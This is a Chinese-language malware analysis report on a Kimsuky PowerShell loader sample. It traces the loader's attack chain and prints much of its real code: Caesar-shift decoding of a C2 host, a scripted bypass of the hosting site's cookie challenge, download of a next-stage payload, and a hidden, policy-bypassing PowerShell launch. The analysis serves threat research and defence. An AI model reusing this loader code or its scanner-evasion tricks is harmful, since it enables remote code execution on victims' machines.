# [sample] 朝鲜 Kimsuky 内联凯撒位移 +3 加密 PowerShell 载荷（运行时将 Efaabk 解密为 Hidden + 格式化切片拼装 -WindowStyle/-EncodedCommand 实样）

* **攻击类型**：APT 定向鱼叉投递 · 二阶段 PowerShell 恶意加载器（多偏移量内联凯撒位移混淆 + `-f` 格式化切片拼装参数 + `aes.js` Cookie 挑战绕过）
* **活跃时间与地区**：2026-06-16（样本捕获入库） · 归属朝鲜国家级组织 Kimsuky（Emerald Sleet）涉韩/智库/外交鱼叉攻击链二阶段投递 · 原文未披露具体受害机构、发案数与感染量统计
* **涉事软件与样本**：二阶段脚本 `a557cb887387188193688381e46f9abc27fc5d374b23aaa8f24dafca3934e590.ps1`（4,322 字节 / 4.3 KB 全明文可读单行 PowerShell 脚本） · 归属家族 `Kimsuky-Caesar3-PS1`（`Kimsuky`） · 内联凯撒解码还原的远控托管基址 `http://ryo.gamer.free`（拉取 `/aes.js`、`/?i=1` 验证挑战页及下一阶段载荷 `/ryo.txt`） · 伪装请求头 `Edge 141 / Chrome 141` · 运行时调用系统组件 `cscript` 与 `powershell.exe` · SHA-256：`a557cb887387188193688381e46f9abc27fc5d374b23aaa8f24dafca3934e590` · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Kimsuky-Caesar3-PS1_a557cb887387_a557cb887387188193688381e46f9abc27fc5d374b23aaa8f24dafca3934e590.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Kimsuky-Caesar3-PS1_a557cb8873871881.ps1`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：鱼叉诱饵文档触发二阶段 PowerShell 加载器

* **行为序列与强迫交互**：
  1. 在 Kimsuky 针对智库学者或外交通讯目标的定向鱼叉链条中（关联假记者智库约稿及恶意 HWP/CHM/LNK 文档诱骗），初始诱饵被打开并交互后，在后台拉起该 4.3 KB 的二阶段 PowerShell 加载器脚本。
  2. 该脚本本身为纯后台执行组件，不包含任何面向终端用户的弹窗或诱导界面，脚本顶部定义了生成 7 位随机字母数字字符串的辅助函数 `Get-RandomName`，主体包裹在 `try { ... } catch { }` 静默容错块中运行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：多偏移量凯撒加密还原 C2 地址并借 `cscript` 求解 `aes.js` 反爬挑战

* **行为序列与强迫交互**：
  1. 脚本内部函数 `g-c` 通过字符拼接构造 `http://ryo.gamer.free/aes.js` 并使用 `Invoke-WebRequest` 下载加密挑战脚本至 `%TEMP%\aes.js`。
  2. 随后对密文 `'pbbx://zgw.oiumz.nzmm'` 执行内联凯撒位移（`+18`）实时解密出 `http://ryo.gamer.free`，并伪装为 `Edge/141.0.0.0` 浏览器发起请求获取受托管商防机器人挑战保护的 HTML 页面。
  3. 函数再通过凯撒位移 `+10` 解密 HTML 前缀模板 `<html><body><script type="text/javascript" src="/aes.js" ></script><script>`，将末尾重定向及 `<noscript>` 提示替换为 `WScript.Echo(toHex(slowAES.decrypt(c,2,a,b)));` 并剔除 `document.`，追加写入 `%TEMP%\aes.js` 后调用 `cscript /nologo` 本地执行计算得出 32 位十六进制认证 Cookie 值，随即删除临时 JS 文件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：携带 `__test` Cookie 拉取三阶段载荷并回填参数

* **行为序列与强迫交互**：
  1. 主体逻辑利用凯撒位移 `+19` 将 `'__alza'` 解密为 Cookie 名 `'__test'`，将 `g-c` 计算所得 Cookie 值写入 `Microsoft.PowerShell.Commands.WebRequestSession`（作用域设为 `ryo.gamer.free`）。
  2. 使用凯撒位移 `+5` 解密完整的伪装 `User-Agent` 字符串后，携带该会话 Cookie 从 `http://ryo.gamer.free/ryo.txt` 下载下一阶段 PowerShell 载荷文本，并将其中的占位符 `MID_LOGFOLDER_SUBPATH_PAYLOAD` 替换为 `"Ri8"`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：凯撒 `+3` 解密 `Hidden` 与 `-f` 切片拼装隐蔽拉起加密后门

* **行为序列与强迫交互**：
  1. 脚本将替换后的三阶段脚本文本按 UTF-16LE（`[System.Text.Encoding]::Unicode`）编码为 Base64 字符串。
  2. 为规避静态扫描对 `-NoProfile`、`-ExecutionPolicy Bypass`、`-WindowStyle Hidden`、`-EncodedCommand` 明文参数组合的拦截，脚本一方面使用 `[string]::Format` 与 `-f` 格式化操作符切片拼装开关名，另一方面对 `'Efaabk'` 执行模 26 凯撒位移 `+3` 实时解密出 `'Hidden'`。
  3. 最终通过 `Start-Process` 配合 `-WindowStyle Hidden -Wait` 无窗口派生 `powershell.exe` 执行解码后的三阶段远控窃密载荷。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **关键混淆片段与实测解密映射（实样 `a557cb88...ps1`，4,322 字节）**：
  * 脚本在单行内混用 **4 组不同偏移量的模 26 内联凯撒位移**、**`-f` / `[string]::Format` 切片** 与 **`-join` 字符数组拼接**，实测原码核心片段如下：
```powershell
# 1. 凯撒 +18 解密 C2 基址 -> http://ryo.gamer.free
$mUEHvgus = Invoke-WebRequest -Uri ($(-join('pbbx://zgw.oiumz.nzmm'.ToCharArray()|%{$c=[int]$_;if($c-ge65-and$c-le90){[char](65+(($c-65+18)%26))}elseif($c-ge97-and$c-le122){[char](97+(($c-97+18)%26))}else{[char]$c}}))) -UseBasicParsing ...

# 2. 凯撒 +10 解密 HTML Challenge 头部并利用 cscript 执行 slowAES.decrypt 提取 __test Cookie
$Gj2KKcCO = $NmXPfOqo7.replace(($(-join('<xjcb><reto><ishyfj jofu="junj/zqlqishyfj" ihs="/qui.zi" ></ishyfj><ishyfj>'.ToCharArray()|%{$c=[int]$_;...($c-65+10)%26...}))), (''));
...
$E95CXQk2Kje8nJ = cscript /nologo $CcyfR0K4KE;
Remove-Item $CcyfR0K4KE;

# 3. 凯撒 +19 解密 Cookie 名 __test，拉取 /ryo.txt 并替换占位符 MID_LOGFOLDER_SUBPATH_PAYLOAD -> "Ri8"
$E95CXQk2Kje8nJ = New-Object System.Net.Cookie(($(-join('__alza'.ToCharArray()|%{$c=[int]$_;...($c-65+19)%26...}))), (g-c), ('/'), ...);
$smxTbxN21 = (Invoke-WebRequest -Uri ((-join('http',':','/','/ryo.','game','r.f','ree/ryo.','tx','t'))) ... -WebSession $q4RGYKpg4h6OWSj).Content;
$smxTbxN21 = $smxTbxN21 -replace (('{0}{1}{2}{3}{4}{5}{6}{7}{8}{9}' -f 'MID','_LOGF','OLDER','_SU','B','PA','TH_P','A','YLOA','D')), ('"' + "Ri8" + ('{0}' -f '"'));

# 4. 格式化切片拼装参数 + 凯撒 +3 将 'Efaabk' 解密为 'Hidden'
Start-Process -FilePath ('{0}{1}{2}{3}{4}{5}' -f 'powe','rsh','el','l.','ex','e') -ArgumentList @(
  ([string]::Format('{0}{1}{2}{3}{4}{5}','-','N','oPro','f','il','e')),
  ([string]::Format('{0}{1}{2}{3}{4}{5}{6}{7}','-Ex','ecut','i','o','nPol','i','c','y')),
  ('By'+'p'+'a'+'ss'),
  ('{0}{1}{2}{3}{4}' -f '-Win','do','wSty','l','e'),
  $(-join('Efaabk'.ToCharArray()|%{$c=[int]$_;if($c-ge65-and$c-le90){[char](65+(($c-65+3)%26))}elseif($c-ge97-and$c-le122){[char](97+(($c-97+3)%26))}else{[char]$c}})),
  ('{0}{1}{2}{3}{4}' -f '-','Encod','edCo','mman','d'),
  $pgZ5WqieI63H
) -WindowStyle Hidden -Wait;
```
* **凯撒位移与静态对抗汇总**：
  * 位移 `+3`：`'Efaabk'` → `'Hidden'`
  * 位移 `+5`：`'Hjudggv/5.0 (Rdiyjrn IO 10.0; ...)'` → `Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Edg/141.0.0.0`
  * 位移 `+10`：`'<xjcb><reto><ishyfj ...>'` → `'<html><body><script type="text/javascript" src="/aes.js" ></script><script>'`
  * 位移 `+18`：`'pbbx://zgw.oiumz.nzmm'` → `'http://ryo.gamer.free'`
  * 位移 `+19`：`'__alza'` → `'__test'`
  * **免费托管防自动化绕过**：针对免费空间 `gamer.free` 返回的 `slowAES` JavaScript 浏览器 Cookie 校验页面，恶意脚本直接借 Windows 内置 WSH 引擎 `cscript` 解析执行 `aes.js` 并剥离 `document.` DOM 依赖，自动算出有效 `__test` Cookie 完成纯命令行载荷拉取。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本篇由原样本归档记录及本地实样静态逆向直接整理，关联父级事件档案 `wiki/[APT攻击] APT Campaigns/[APT] Kimsuky（Emerald Sleet）假记者智库约稿与恶意HWP-LNK文档诱骗.md`）
* **真实下载样本**：
  * 来源池：`live_malwarebazaar` · SHA-256：`a557cb887387188193688381e46f9abc27fc5d374b23aaa8f24dafca3934e590`
  * 本地样本总库原始归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Kimsuky-Caesar3-PS1_a557cb887387_a557cb887387188193688381e46f9abc27fc5d374b23aaa8f24dafca3934e590.zip`
  * 本地样本总库解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Kimsuky-Caesar3-PS1_a557cb8873871881.ps1`
